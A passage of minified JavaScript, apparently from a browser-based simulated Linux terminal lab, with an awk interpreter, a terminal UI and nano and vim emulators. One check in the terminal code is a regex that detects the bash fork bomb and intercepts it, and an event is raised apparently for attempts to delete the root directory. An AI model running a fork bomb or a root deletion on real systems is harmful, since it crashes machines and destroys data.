d.RSTART=M?M.index+1:0,d.RLENGTH=M?M[0].length:-1,d.RSTART}case"sub":case"gsub":{let M=k[2]??["$",["n",0]],$=0,E=P(k[0]),W=m(g(_(M))).replace(new RegExp(E.source,v[1]==="gsub"?"g":""),z=>($++,I(1).replace(/\\&/g,"\0").replace(/&/g,z).replace(/\0/g,"&")));return $&&H(M,W),$}}}}throw new Q("awk: cmd. line:1: syntax error",2)},G=v=>{let k=new Error(v);return k.awk=v,k},j={},O=v=>{if(++p>2e6)throw new Q("awk: program ran too long",2);switch(v[0]){case"blk":v[1].forEach(O);break;case"print":case"printf":{let k=v[0]==="print"?(v[1].length?v[1].map(I=>m(g(_(I)))).join(d.OFS):h[0])+d.ORS:s(m(g(_(v[1][0]))),v[1].slice(1).map(I=>m(g(_(I)))));if(v[2]){let I=m(g(_(v[2][1])));r(k,I,v[2][0]===">>"||j[I]),j[I]=1}else r(k);break}case"e":_(v[1]);break;case"if":y(_(v[1]))?O(v[2]):v[3]&&O(v[3]);break;case"for":for(v[1]&&_(v[1]);!v[2]||y(_(v[2]));){try{O(v[4])}catch(k){if(k.awk==="break")break;if(k.awk!=="continue")throw k}if(v[3]&&_(v[3]),++p>2e6)throw new Q("awk: program ran too long",2)}break;case"forin":for(let k of[...c[v[2]]?.keys()??[]]){d[v[1]]=new w(k);try{O(v[3])}catch(I){if(I.awk==="break")break;if(I.awk!=="continue")throw I}}break;case"del":v[1][0]==="ix"?c[v[1][1]]?.delete(v[1][2].map(k=>m(g(_(k)))).join("")):delete c[v[1][1]];break;default:throw G(v[0])}},S=v=>{for(let[k,I]of l)k?.[0]===v&&k.length===1&&O(I)},R=v=>v?.length===1&&(v[0]==="BEGIN"||v[0]==="END");try{if(S("BEGIN"),l.some(([v])=>v?.[0]!=="BEGIN"||v.length>1))for(let v of t){d.FNR=0,d.FILENAME=v.name;for(let k of we(v.text)){d.NR++,d.FNR++,b(k);try{for(let[I,q]of l){if(R(I))continue;let M;I?I[0]==="rng"?(M=I[3].on,!M&&y(_(I[1]))&&(M=I[3].on=!0),M&&y(_(I[2]))&&(I[3].on=!1)):M=y(_(I)):M=!0,M&&O(q??["print",[]])}}catch(I){if(I.awk!=="next")throw I}}}}catch(v){if(v.awk!=="exit")throw v}try{S("END")}catch(v){if(v.awk!=="exit")throw v}}L.awk=async e=>{let{printf:t}=await Promise.resolve().then(()=>(at(),nn)),[o,n]=X(e,"F:v:f:",{},{stopAtFirst:!0,code:2}),s={};e.args.forEach((l,d)=>{let c=/^(\w+)=([\s\S]*)$/.exec(l==="-v"?e.args[d+1]??"":/^-v./.test(l)?l.slice(2):"");c&&(s[c[1]]=/^-?\d+(\.\d+)?$/.test(c[2])?+c[2]:c[2])});let r=o.f?e.vfs.read(e.abs(o.f),e.who):n.shift();if(r===void 0)throw new Q("Usage: awk [POSIX or GNU style options] [--] 'program' file ...",2);let a=e.input(n);return Fs(r,a,{fs:o.F==="\\t"?"	":o.F??" ",vars:s,printf:t,now:()=>e.sh.now(),out:(l,d,c)=>{d&&d!=="/dev/stderr"?e.vfs.write(e.abs(d),l,e.who,{append:!!c}):e.out(l)}}),a.bad?2:0};L.gawk=L.awk;uo();var Xt={30:"k",31:"r",32:"g",33:"y",34:"b",35:"m",36:"c",37:"w",90:"K"};function To(e,t={}){let o=document.createDocumentFragment(),n=/\x1b\[([\d;]*)m/g,s=0,r,a=l=>{if(!l)return;let d=[t.b&&"tb",t.d&&"td",t.v&&"tv",t.f&&"t"+t.f,t.g&&"tg"+t.g].filter(Boolean).join(" ");o.append(d?i("span",{class:d},l):l)};for(;r=n.exec(e);){a(e.slice(s,r.index)),s=n.lastIndex;for(let l of(r[1]||"0").split(";").map(Number))l?l===1?t.b=1:l===2?t.d=1:l===7?t.v=1:Xt[l]?t.f=Xt[l]:Xt[l-10]&&(t.g=Xt[l-10]):t.b=t.d=t.v=t.f=t.g=null}return a(e.slice(s)),o}var So=class{constructor(t,o){this.ctx=o,this.m=o.machine,this.st={},this.queue=[],this.hi=null,this.busy=!1,this.cols=80,this.out=i("pre.t-out",{ariaLive:"off"}),this.prompt=i("span.t-prompt"),this.mirror=i("span.t-mirror"),this.line=i("div.t-line",{},this.prompt,this.mirror),this.ta=i("textarea.t-in",{rows:1,spellcheck:!1,autocapitalize:"off",autocomplete:"off",ariaLabel:"Terminal input","data-focus":""}),this.ta.setAttribute("autocorrect","off"),this.ta.dataset.focus="",this.scroll=i("div.t-scroll",{},this.out,this.line),this.keys=i("div.t-keys",{},[["Tab","Tab"],["Ctrl+C","c"],["↑","ArrowUp"],["↓","ArrowDown"],["|","|"],["/","/"],["-","-"],["~","~"],[">",">"],["Esc","Escape"]].map(([s,r])=>i("button",{type:"button",onPointerdown:a=>{a.preventDefault(),r.length===1&&s!=="Ctrl+C"?this.mode?this.mode.key({key:r,preventDefault(){}}):this.insert(r):this.key({key:r,ctrlKey:s==="Ctrl+C",preventDefault(){},fake:!0}),this.ta.focus()}},s))),this.el=i("div.term",{onMousedown:s=>{this.md=[s.clientX,s.clientY]},onMouseup:s=>{!String(getSelection())&&!s.target.closest(".t-full textarea,.t-full button,.t-keys")&&this.ta.focus({preventScroll:!0})}},this.scroll,this.ta,this.keys),t.append(this.el),this.ta.addEventListener("input",()=>{if(this.mode){this.mode.text&&this.mode.text(this.ta.value),this.ta.value="";return}this.draw()}),this.ta.addEventListener("keydown",s=>this.key(s)),this.ta.addEventListener("paste",s=>this.paste(s));for(let s of["focus","blur"])this.ta.addEventListener(s,()=>{this.el.classList.toggle("foc",s==="focus"),this.draw()});document.addEventListener("selectionchange",this.sel=()=>{document.activeElement===this.ta&&this.draw()}),this.ro=new ResizeObserver(()=>this.measure()),this.ro.observe(this.el);let n=this.sh=new It({...this.m,user:this.m.user,cmds:L,missing:[...this.m.missing??[]],note:(s,...r)=>this.note(s,...r)});n.term=this,this.m.sh=n,n.history=this.m.history??=[],Object.assign(n.aliases,{ls:"ls --color=auto",grep:"grep --color=auto",ll:"ls -alF",la:"ls -A",l:"ls -CF"}),this.m.start&&(n.cwd=this.m.start),n.vars.PWD=n.cwd,this.m.banner!==!1&&this.write(`Welcome to Ubuntu 24.04.1 LTS (GNU/Linux 6.8.0-49-generic x86_64)

  This is a simulated computer. Nothing here can harm yours.
  \x1B[32mman ls\x1B[0m opens the manual. \x1B[32mCtrl+C\x1B[0m stops a command.

Last login: Tue Nov 17 17:41:09 2026 from 10.20.4.31
`),this.showPrompt(),requestAnimationFrame(()=>this.measure())}note(t,...o){let n=this.ctx.state;if(t!=="invoke"){if(t==="ran"){o[2]===0&&o[0]!=="["&&ue.cmd(o[0]),n?.note("ran",o[0],o[1],o[2]);return}if(t==="rmroot"){n?.note("egg","rmroot");return}n?.note(t,...o)}}measure(){let t=i("span",{style:{visibility:"hidden",position:"absolute"}},"M".repeat(40));this.out.append(t);let o=t.getBoundingClientRect().width/40;t.remove(),o&&(this.cw=o,this.cols=Math.max(24,Math.floor((this.scroll.clientWidth-24)/o)),this.rows=Math.max(6,Math.floor((this.scroll.clientHeight-16)/(this.lh=parseFloat(getComputedStyle(this.out).lineHeight)||19)))),this.mode?.resize?.()}write(t){if(t){if(t.includes("\b")&&(t=t.replace(/[^\n]\x08/g,"")),this.out.lastChild?.nodeType===3&&this.out.childNodes.length>6e3)for(;this.out.childNodes.length>4e3;)this.out.firstChild.remove();this.out.append(To(t,this.st)),this.pin()}}pin(){this.pinning||(this.pinning=!0,requestAnimationFrame(()=>{this.pinning=!1,this.scroll.scrollTop=this.scroll.scrollHeight}))}clear(){K(this.out),this.st={}}promptNodes(){if(this.asking)return[this.asking.prompt];if(this.more)return["> "];let t=this.sh.prompt();return[i("b.p-u",{class:t.user==="root"?"root":""},`${t.user}@${t.host}`),":",i("b.p-d",{},t.dir),t.sym+" "]}showPrompt(){K(this.prompt).append(...this.promptNodes()),this.line.hidden=!1,this.draw(),this.pin()}draw(){if(this.mode)return;let t=this.ta.value,o=this.ta.selectionStart??t.length,n=this.ta.selectionEnd??o,s=this.asking?.secret;if(K(this.mirror),s){this.mirror.append(i("i.caret",{}," "));return}this.mirror.append(t.slice(0,o)),o!==n?this.mirror.append(i("mark",{},t.slice(o,n)),t.slice(n)):this.mirror.append(i("i.caret",{},t[o]&&t[o]!==`
`?t[o]:" "),t.slice(o+1))}insert(t){let o=this.ta.selectionStart,n=this.ta.selectionEnd;this.ta.setRangeText(t,o,n,"end"),this.draw()}setLine(t){this.ta.value=t,this.ta.setSelectionRange(t.length,t.length),this.draw(),this.pin()}type(t){this.mode||this.busy||(this.setLine(t),this.ta.focus())}paste(t){let o=t.clipboardData?.getData("text")??"";if(this.mode?.paste){t.preventDefault(),this.mode.paste(o);return}if(!o.includes(`
`))return;t.preventDefault();let n=o.replace(/\r/g,"").split(`
`);this.insert(n.shift());let s=n.pop();this.queue.push(...n,{rest:s}),this.enter()}key(t){if(this.mode){this.mode.key(t)!==!1&&t.preventDefault();return}let o=t.key,n=this.ta,s=t.ctrlKey&&!t.metaKey&&!t.altKey,r=n.value,a=n.selectionStart,l=()=>t.preventDefault();if(s&&o.toLowerCase()==="c"){if(String(getSelection())&&!t.fake&&!this.busy)return;if(l(),this.busy&&!this.asking)this.write(`^C
`),this.sh.job?.interrupt(),this.ctx.state?.set("ctrlc");else{if(this.commit("^C"),this.more="",this.asking){let d=this.asking;this.asking=null,d.reject(new Le)}else this.sh.code=130,this.showPrompt();this.ctx.state?.set("ctrlc")}this.queue=[];return}if(s&&o.toLowerCase()==="z"&&this.busy){l(),this.write("^Z"),this.sh.job?.stop()||this.write(`
`),this.ctx.state?.set("ctrlz");return}if(this.rs&&this.rsKey(t)){l();return}if(o==="Enter"){l(),this.enter();return}if(this.busy&&!this.asking){s&&o.toLowerCase()==="l"&&(l(),this.clear()),o==="Tab"&&l();return}if(s)switch(o.toLowerCase()){case"l":l(),this.clear(),this.ctx.state?.set("ctrll");return;case"d":r?(l(),n.setRangeText("",a,a+1,"end"),this.draw()):(l(),this.asking||this.exitShell(0,!0));return;case"a":l(),n.setSelectionRange(0,0),this.draw(),this.ctx.state?.set("ctrla");return;case"e":l(),n.setSelectionRange(r.length,r.length),this.draw();return;case"u":l(),this.kill=r.slice(0,a),n.value=r.slice(a),n.setSelectionRange(0,0),this.draw(),this.ctx.state?.set("ctrlu");return;case"k":l(),this.kill=r.slice(a),n.value=r.slice(0,a),this.draw();return;case"y":l(),this.insert(this.kill??"");return;case"w":{l();let d=/\S*\s*$/.exec(r.slice(0,a)),c=a-d[0].length;this.kill=d[0],n.value=r.slice(0,c)+r.slice(a),n.setSelectionRange(c,c),this.draw();return}case"p":l(),this.hist(-1);return;case"n":l(),this.hist(1);return;case"r":l(),this.asking||(this.rs={q:"",i:this.sh.history.length,hit:""},this.rsDraw());return}if(o==="Tab"){l(),this.asking||this.tab();return}if(this.tabs=0,o==="ArrowUp"){l(),this.asking||this.hist(-1);return}if(o==="ArrowDown"){l(),this.asking||this.hist(1);return}if(o==="PageUp"||o==="PageDown"){l(),this.scroll.scrollBy(0,(o==="PageUp"?-1:1)*this.scroll.clientHeight*.8);return}if(o==="Escape"){t.stopPropagation?.();return}["ArrowLeft","ArrowRight","Home","End"].includes(o)&&requestAnimationFrame(()=>this.draw())}hist(t){let o=this.sh.history;if(o.length){if(this.hi==null){if(t>0)return;this.save=this.ta.value,this.hi=o.length}this.hi=Math.max(0,Math.min(o.length,this.hi+t)),this.setLine(this.hi===o.length?this.save??"":o[this.hi]),this.hi===o.length&&(this.hi=null),this.ctx.state?.set("history-arrow")}}rsDraw(){K(this.prompt).append(`(${this.rs.bad?"failed ":""}reverse-i-search)\`${this.rs.q}': `),this.ta.value=this.rs.hit,this.draw()}rsKey(t){let o=this.rs,n=t.key,s=r=>{for(let a=r;a>=0;a--)if(this.sh.history[a]?.includes(o.q)){o.i=a,o.hit=this.sh.history[a],o.bad=!1;return}o.bad=!0};return t.ctrlKey&&n.toLowerCase()==="r"?(s(o.i-1),this.rsDraw(),!0):n==="Backspace"?(o.q=o.q.slice(0,-1),s(this.sh.history.length-1),this.rsDraw(),!0):n.length===1&&!t.ctrlKey&&!t.metaKey?(o.q+=n,s(Math.min(o.i,this.sh.history.length-1)),this.rsDraw(),!0):["Shift","Control","Alt","Meta"].includes(n)?!0:(this.rs=null,this.showPrompt(),this.setLine(o.hit),o.hit&&this.ctx.state?.set("ctrlr"),n==="Escape"||t.ctrlKey&&n==="g")}tab(){let t=this.ta.value.slice(0,this.ta.selectionStart),o=this.ta.value.slice(this.ta.selectionStart),{word:n,items:s}=Pt(this.sh,t);if(!s.length){V("tick");return}let r=t.slice(0,t.length-n.length),a=d=>{this.ta.value=r+d+o;let c=(r+d).length;this.ta.setSelectionRange(c,c),this.draw()};if(s.length===1){a(s[0].v),this.tabs=0,this.ctx.state?.set("tab");return}let l=s[0].v;for(let{v:d}of s)for(;!d.startsWith(l);)l=l.slice(0,-1);if(l=l.trimEnd(),l.length>n.length){a(l),this.ctx.state?.set("tab");return}this.tabs=(this.tabs??0)+1,this.tabs>1&&(this.commit(""),s.length>120?this.write(`Display all ${s.length} possibilities? Too many to list here. Type another letter first.
`):this.write(Rt(s.map(d=>({s:d.label,w:d.label.length})),this.cols)),this.ctx.state?.set("tabtab"),this.showPrompt())}commit(t=""){let o=this.asking?.secret,n=document.createDocumentFragment();n.append(...[...this.prompt.childNodes].map(s=>s.cloneNode(!0)),o?"":this.ta.value,t,`
`),this.st={},this.out.append(n)}async enter(){let t=this.ta.value;if(this.busy&&!this.asking){this.write(`
`),this.ta.value="";return}if(this.commit(),this.ta.value="",this.hi=null,this.asking){let n=this.asking;this.asking=null,this.line.hidden=!0,n.resolve(t);return}this.rs&&(this.rs=null);let o=this.more?this.more+`
`+t:t;if(!o.trim())return this.write(this.sh.reap()),this.showPrompt(),this.next();if(!this.more){let n=this.expandHist(o);if(n===null)return this.showPrompt(),this.next();n!==o&&(this.write(n+`
`),o=n)}if(/^\s*:\s*\(\)\s*\{\s*:\s*\|\s*:\s*&\s*\}\s*;\s*:/.test(o))return this.sh.history.push(o),this.ctx.state?.note("egg","forkbomb"),this.write(`bash: fork: retry: Resource temporarily unavailable
bash: fork: retry: Resource temporarily unavailable
bash: fork: nice try. This shell can count.
`),this.showPrompt(),this.next();try{tt(o),this.more=""}catch(n){if(n instanceof fe)return this.more=o,this.showPrompt(),this.next();if(this.more="",n instanceof Me)return this.push(o),this.write(`bash: ${n.message}
`),this.sh.code=2,this.ctx.state?.note("line",o,2),this.showPrompt(),this.next();throw n}this.push(o),this.busy=!0,this.line.hidden=!0;try{let n=await this.sh.run(o);this.ctx.state?.note("line",o,n)}catch(n){console.error(n),this.write(`bash: something went wrong in the simulation: ${n.message}
`)}this.busy=!1,!this.dead&&(this.out.lastChild&&!/\n$/.test(this.out.textContent.slice(-1))&&this.write(`
`),this.write(this.sh.reap()),this.showPrompt(),this.next())}push(t){let o=this.sh.history;o.at(-1)!==t&&o.push(t)}next(){let t=this.queue.shift();if(t!==void 0){if(typeof t=="object"){this.insert(t.rest);return}this.ta.value=t,this.enter()}}expandHist(t){let o=this.sh.history,n=null;if(!/!/.test(t))return t;let s=t.replace(/'[^']*'|!(!|\$|-?\d+|[A-Za-z][\w-]*)/g,(r,a)=>{if(!a)return r;let l;return a==="!"?l=o.at(-1):a==="$"?l=o.at(-1)?.split(/\s+/).at(-1):/^-?\d+$/.test(a)?l=+a<0?o.at(+a):o[+a-1]:l=o.findLast(d=>d.startsWith(a)),l===void 0?(n=r,r):l});return n?(this.write(`bash: ${n}: event not found
`),null):(s!==t&&this.ctx.state?.set("bang"),s)}ask(t,{secret:o=!1}={}){return new Promise((n,s)=>{this.asking={prompt:i("span",{},t),secret:o,resolve:n,reject:s},this.out.lastChild&&!/\n$/.test(this.out.textContent.slice(-1))&&this.out.textContent&&this.write(`
`),this.showPrompt(),this.ta.focus(),this.queue.length&&typeof this.queue[0]=="string"&&this.next()})}exitShell(t,o){let n=this.sh.popFrame();o&&(this.commit(),this.write(n?`logout
`:"")),n?(n.users&&(this.sh.users=n.users),n.kind==="ssh"&&this.write(`Connection to ${n.label} closed.
`),this.ctx.state?.note("left",n.kind)):this.write(`logout
This is your last shell, so the lab keeps it open.
`),o&&this.showPrompt()}full(t){return new Promise(o=>{let n=i("div.t-full"),s=this.mode,r=a=>{n.remove(),this.mode=s,this.el.classList.toggle("is-full",!!s),this.ta.value="",this.ta.focus(),o(a)};this.el.append(n),this.el.classList.add("is-full"),this.ta.value="",this.mode=t(n,r),this.ta.focus(),this.mode.resize?.()})}pager(t,{title:o="",numbers:n=!1,man:s=!1}={}){return this.full((r,a)=>{let l=t.replace(/\n$/,"").split(`
`),d=i("pre.pg"),c=i("div.pg-bar");r.append(d,c);let h=0,p=null,u=null,m="",f=n,w=()=>Math.max(1,Math.floor(d.clientHeight/(this.lh||19))),g=this.ctx.state,y=()=>Math.max(0,l.length-w()),b=()=>{let H=w();h=Math.max(0,Math.min(y(),h)),K(d);let A=l.slice(h,h+H);A.forEach((_,G)=>{let j=i("div.pg-l");if(f&&j.append(i("span.td",{},String(h+G+1).padStart(6)+" ")),u&&u.test(_.replace(/\x1b\[[\d;]*m/g,""))){let O=_.replace(/\x1b\[[\d;]*m/g,""),S,R=new RegExp(u.source,"gi"),v=0;for(;(S=R.exec(O))&&S[0];)j.append(O.slice(v,S.index),i("mark",{},S[0])),v=R.lastIndex;j.append(O.slice(v))}else j.append(To(_||" "));d.append(j)});for(let _=A.length;_<H;_++)d.append(i("div.pg-l.tK",{},"~"));let P=h>=y();K(c).append(p!=null?p+"▏":m?i("span.tv",{},m):i("span.tv",{},s?` ${o} line ${h+1}${P?" (END)":""} (q to quit, / to search) `:P?"(END)":h===0?o:`${o} ${Math.round((h+H)/l.length*100)}%`)),p==null&&!m&&!s&&!P&&c.append(i("span.td",{},"  space next page   / search   q quit")),m=""},C=(H,A)=>{for(let P=H;P>=0&&P<l.length;P+=A)if(u.test(l[P].replace(/\x1b\[[\d;]*m/g,""))){h=P,b();return}m="Pattern not found  (press RETURN)",b()};return r.addEventListener("wheel",H=>{h+=Math.sign(H.deltaY)*3,b()},{passive:!0}),{resize:b,key:H=>{let A=H.key;if(A.length>1&&/^(Shift|Control|Alt|Meta|CapsLock)$/.test(A)||H.metaKey)return!1;if(p!=null){if(A==="Enter"){let _=p.slice(1),G=p[0];if(p=null,G==="/"&&_){try{u=new RegExp(_,"i")}catch{u=new RegExp(_.replace(/[.*+?^${}()|[\]\\]/g,"\\$&"),"i")}g?.set("pager-search"),C(h+(u.test(l[h]??"")?1:0),1);return}if(G===":"&&_==="q")return a();b()}else A==="Escape"?(p=null,b()):A==="Backspace"?(p=p.length>1?p.slice(0,-1):null,b()):A.length===1&&!H.ctrlKey&&(p+=A,b());return}let P=w();if(A==="q"||A==="Q"||H.ctrlKey&&A==="c")return g?.set("pager-quit"),a();if(A===" "||A==="f"||A==="PageDown")h+=P-1,g?.set("pager-page");else if(A==="b"||A==="PageUp")h-=P-1;else if(A==="d")h+=P>>1;else if(A==="u")h-=P>>1;else if(A==="j"||A==="ArrowDown"||A==="Enter")h++;else if(A==="k"||A==="ArrowUp")h--;else if(A==="g"||A==="Home")h=0;else if(A==="G"||A==="End")h=y(),g?.set("pager-end");else if(A==="/")p="/";else if(A===":")p=":";else{if(A==="n"&&u)return C(h+1,1);if(A==="N"&&u)return C(h-1,-1);if(A==="h")m="space/b: page  j/k: line  g/G: top/end  /word: search  n/N: next/previous  q: quit";else return!1}b()}}})}nano(t,o,n){let s=n.vfs,r=n.who,a="",l=!0,d="";if(t)try{a=s.read(t,r),l=!1,this.sh.note("read",t)}catch(c){c.code!=="ENOENT"&&(d=c.message)}return this.full((c,h)=>{let p=o??"",u="",m=null,f=i("div.na-h"),w=i("textarea.na-e",{spellcheck:!1,value:a,ariaLabel:"nano editor"}),g=i("div.na-m"),y=i("div.na-a",{hidden:!0}),b=i("div.na-f");w.setAttribute("autocorrect","off"),w.setAttribute("autocapitalize","off"),c.classList.add("nano"),c.append(f,w,g,y,b);let C=a,H=()=>w.value!==C,A=q=>{K(g),q&&g.append(i("span.tv",{},`[ ${q} ]`))},P=()=>{K(f).append(i("span",{},"  GNU nano 7.2"),i("span",{},p||"New Buffer"),i("span",{},H()?"Modified  ":""))},_=q=>q.replace("^","").toLowerCase(),G=q=>{K(b).append(...q.map(([M,$])=>i("button",{type:"button",tabIndex:-1,onPointerdown:E=>{E.preventDefault(),I(_(M))}},i("b",{},M)," "+$)))},j=[["^G","Help"],["^O","Write Out"],["^W","Where Is"],["^K","Cut"],["^X","Exit"],["^R","Read File"],["^\\","Replace"],["^U","Paste"],["^C","Location"],["^/","Go To Line"]];G(j);let O=(q,M,$,E)=>{m={cb:E,keys:$},y.hidden=!1,K(y).append(i("span",{},q));let W=null;M!=null&&(W=i("input",{value:M,spellcheck:!1,ariaLabel:q}),y.append(W),W.focus(),W.select(),W.addEventListener("keydown",z=>{if(z.stopPropagation(),z.key==="Enter"){z.preventDefault();let U=W.value;S(),E(U)}else(z.key==="Escape"||z.ctrlKey&&z.key.toLowerCase()==="c")&&(z.preventDefault(),S(),A("Cancelled"))})),G($)},S=()=>{m=null,y.hidden=!0,G(j),w.focus()},R=q=>O("File Name to Write: ",p,[["^C","Cancel"]],M=>{if(!M)return A("Cancelled");let $=this.sh.abs(M);try{let E=w.value;E&&!E.endsWith(`
`)&&(E+=`
`),s.write($,E,r),C=w.value=E,p=M,this.sh.note("wrote",$),this.ctx.state?.set("nano-saved"),A(`Wrote ${E.split(`
`).length-1} lines`),P(),q?.()}catch(E){A(`Error writing ${M}: ${E.message}`),V("bad")}}),v=()=>{let q=w.selectionStart,M=w.value,$=M.lastIndexOf(`
`,q-1)+1,E=M.indexOf(`
`,q);return E<0?E=M.length:E++,[$,E]},k=-1,I=q=>{if(m){if(q==="c")S(),A("Cancelled");else if(m.yn){let M=m.yn;q==="y"?(S(),M(!0)):q==="n"&&(S(),M(!1))}return}if(q==="x"){if(!H())return h();O("Save modified buffer? ",null,[["Y","Yes"],["N","No"],["^C","Cancel"]],null),m.yn=M=>M?R(h):h();return}if(q==="o")return R();if(q==="k"){let[M,$]=v(),E=w.value.slice(M,$);u=k===M?u+E:E,k=M,w.setRangeText("",M,$,"start"),P();return}if(q==="u"){w.setRangeText(u,w.selectionStart,w.selectionEnd,"end"),P();return}if(q==="w")return O("Search: ",this.lastS??"",[["^C","Cancel"]],M=>{this.lastS=M;let $=w.value.toLowerCase(),E=$.indexOf(M.toLowerCase(),w.selectionEnd);if(E<0&&(E=$.indexOf(M.toLowerCase())),E<0)return A(`"${M}" not found`);w.setSelectionRange(E,E+M.length);let W=$.slice(0,E).split(`
`).length;w.scrollTop=Math.max(0,(W-5)*(this.lh??19)),this.ctx.state?.set("nano-search")});if(q==="\\")return O("Search (to replace): ","",[["^C","Cancel"]],M=>M&&O(`Replace "${M}" with: `,"",[["^C","Cancel"]],$=>{let E=w.value.split(M).length-1;w.value=w.value.split(M).join($),A(`Replaced ${E} occurrence${E===1?"":"s"}`),P()}));if(q==="/"||q==="_")return O("Enter line number: ","",[["^C","Cancel"]],M=>{let $=w.value.split(`
`),E=Math.max(1,Math.min($.length,+M||1)),W=$.slice(0,E-1).join(`
`).length+(E>1?1:0);w.setSelectionRange(W,W)});if(q==="c"){let M=w.value.slice(0,w.selectionStart).split(`
`);return A(`line ${M.length}/${w.value.split(`
`).length}, col ${M.at(-1).length+1}`)}if(q==="g")return A("Type to edit. ^O saves, ^X exits. ^ means the Ctrl key");if(q==="r")return A("Read File is not part of this simulation")};return w.addEventListener("keydown",q=>{q.stopPropagation();let M=q.key.toLowerCase(),$={f1:"g",f2:"x",f3:"o",f6:"w",f9:"k",f10:"u"}[M];if(m?.yn){q.preventDefault(),I((q.ctrlKey,M));return}if(q.ctrlKey&&!q.metaKey&&!q.altKey&&/^[xokuwgcr\\/_]$/.test(M)||$){q.preventDefault(),I($??M);return}q.key==="Tab"&&(q.preventDefault(),w.setRangeText("	",w.selectionStart,w.selectionEnd,"end")),k=M==="k"?k:-1}),w.addEventListener("input",()=>{P(),A("")}),P(),A(d?`Error reading ${o}: ${d}`:l?t?"New File":"Welcome to nano. For basic help, type Ctrl+G.":`Read ${a.split(`
`).length-1} lines${s.can(s.get(t),"w",r)?"":" (Warning: no write permission)"}`),setTimeout(()=>{w.focus(),w.setSelectionRange(0,0)},0),this.editing=H,{key:()=>!1}}).finally(()=>{this.editing=null})}vim(t,o,n){let s=n.vfs,r=n.who,a="",l=!0;if(t)try{a=s.read(t,r),l=!1,this.sh.note("read",t)}catch(d){if(d.code!=="ENOENT")return this.write(`"${o}" ${d.message}
`),Promise.resolve()}return this.full((d,c)=>{let h=a.replace(/\n$/,"").split(`
`),p=0,u=0,m=0,f="n",w="",g="",y=t?`"${o}" ${l?"[New]":`${h.length}L, ${a.length}B`}`:"",b={t:[],line:!0},C=[],H=[],A=null,P=!1,_=!1,G=o,j=0,O=this.ctx.state;O?.set("vim-open");let S=i("pre.vi"),R=i("div.vi-b");d.append(S,R),t||(h=[""]);let v=()=>{C.push([h.slice(),p,u]),H=[],_=!0},k=()=>h[u]??"",I=()=>{u=Math.max(0,Math.min(h.length-1,u)),p=Math.max(0,Math.min(k().length-(f==="i"?0:1),p)),p<0&&(p=0)},q=()=>{I();let x=Math.max(3,Math.floor(S.clientHeight/(this.lh||19)));u<m&&(m=u),u>=m+x&&(m=u-x+1),K(S);for(let N=0;N<x;N++){let F=m+N,T=i("div.pg-l");if(F>=h.length){T.append(i("span.tb.tfb",{class:"tb tblue"},"~")),S.append(T);continue}P&&T.append(i("span.ty",{},String(F+1).padStart(3)+" "));let D=h[F],Y=f==="v"&&F>=Math.min(j,u)&&F<=Math.max(j,u);if(F===u)T.append(D.slice(0,p),i("i.caret",{class:f==="i"?"thin":""},D[p]??" "),D.slice(p+1));else if(A&&A.test(D)){let J=0,te,B=new RegExp(A.source,"g");for(;(te=B.exec(D))&&te[0];)T.append(D.slice(J,te.index),i("mark",{},te[0])),J=B.lastIndex;T.append(D.slice(J))}else T.append(D||" ");Y&&T.classList.add("tv"),S.append(T)}K(R).append(i("span",{},f===":"?w+"▏":f==="i"?i("b",{},"-- INSERT --"):f==="v"?i("b",{},"-- VISUAL LINE --"):y),i("span",{},`${g}   ${u+1},${p+1}   ${h.length<=x?"All":m===0?"Top":m+x>=h.length?"Bot":Math.round(m/(h.length-x)*100)+"%"}`))},M=x=>{let N=x?this.sh.abs(x):t&&G===o?t:G?this.sh.abs(G):null;if(!N)return y="E32: No file name",!1;try{let F=h.join(`
`)+`
`;return s.write(N,F,r),this.sh.note("wrote",N),x&&!G&&(G=x),_=!1,y=`"${x??G}" ${h.length}L, ${F.length}B written`,O?.set("vim-saved"),!0}catch{return y=`"${x??G}" E212: Can't open file for writing`,!1}},$=x=>{if(A){for(let N=1;N<=h.length+1;N++){let F=(u+x*N+h.length*4)%h.length,T=A.exec(h[F]);if(T){(x>0&&F<=u||x<0&&F>=u)&&(y=`search hit ${x>0?"BOTTOM, continuing at TOP":"TOP, continuing at BOTTOM"}`),u=F,p=T.index,O?.set("vim-search");return}}y=`E486: Pattern not found: ${A.source}`}},E=()=>{let x=w.slice(1),N=w[0];if(f="n",w="",N==="/"||N==="?"){if(x){try{A=new RegExp(x)}catch{A=null,y="E486: Pattern not found: "+x;return}let T=A.exec(k().slice(p+1));T&&N==="/"?(p+=T.index+1,O?.set("vim-search")):$(N==="/"?1:-1)}return}let F;if(/^\d+$/.test(x)){u=+x-1,p=0;return}if(x==="$"){u=h.length-1;return}if(F=/^w(?:rite)?(!)?(?:\s+(\S+))?$/.exec(x)){M(F[2]);return}if(/^(wq|x|wq!|x!)$/.test(x))return!(x[0]==="w"||_)||M()?(O?.set("vim-quit"),c()):void 0;if(x==="q"||x==="qa"){if(_){y="E37: No write since last change (add ! to override)",V("tick");return}return O?.set("vim-quit"),c()}if(x==="q!"||x==="qa!")return O?.set("vim-quit"),O?.set("vim-force"),c();if(/^(set )?nu(mber)?$|^set nu$/.test(x)){P=!0;return}if(/^set no(nu|number)$/.test(x)){P=!1;return}if(/^noh/.test(x)){A=null;return}if(F=/^(%|\d+,\d+|\d+,\$)?s\/((?:\\.|[^/])*)\/((?:\\.|[^/])*)(?:\/([gi]*))?$/.exec(x)){let T=u,D=u;if(F[1]==="%")T=0,D=h.length-1;else if(F[1]){let[B,Z]=F[1].split(",");T=B-1,D=Z==="$"?h.length-1:Z-1}let Y;try{Y=new RegExp(F[2],"g"+(F[4]?.includes("i")?"i":""))}catch{y="E486: bad pattern";return}v();let J=0,te=0;for(let B=T;B<=D&&B<h.length;B++){let Z=0;h[B]=h[B].replace(Y,ee=>Z&&!F[4]?.includes("g")?ee:(Z++,F[3].replace(/\\(.)/g,"$1").replace(/&/g,ee))),Z&&(J+=Z,te++,u=B)}y=J?`${J} substitution${J>1?"s":""} on ${te} line${te>1?"s":""}`:`E486: Pattern not found: ${F[2]}`,J&&O?.set("vim-sub");return}if(x==="help"||x==="h"){y="i insert  Esc normal  :w save  :q quit  :wq both  :q! discard";return}x&&(y=`E492: Not an editor command: ${x}`)},W=x=>{if(x>0){let N=/^(\w+|[^\w\s]+)?\s*/.exec(k().slice(p));p+N[0].length>=k().length&&u<h.length-1?(u++,p=/^\s*/.exec(k())[0].length):p+=N[0].length||1}else{p===0&&u>0&&(u--,p=k().length);let N=/(\w+|[^\w\s]+)\s*$/.exec(k().slice(0,p));p=N?N.index:0}},z=(x,N)=>{if(y="",N&&x==="r"){let J=H.pop();J?(C.push([h.slice(),p,u]),[h,p,u]=J):y="Already at newest 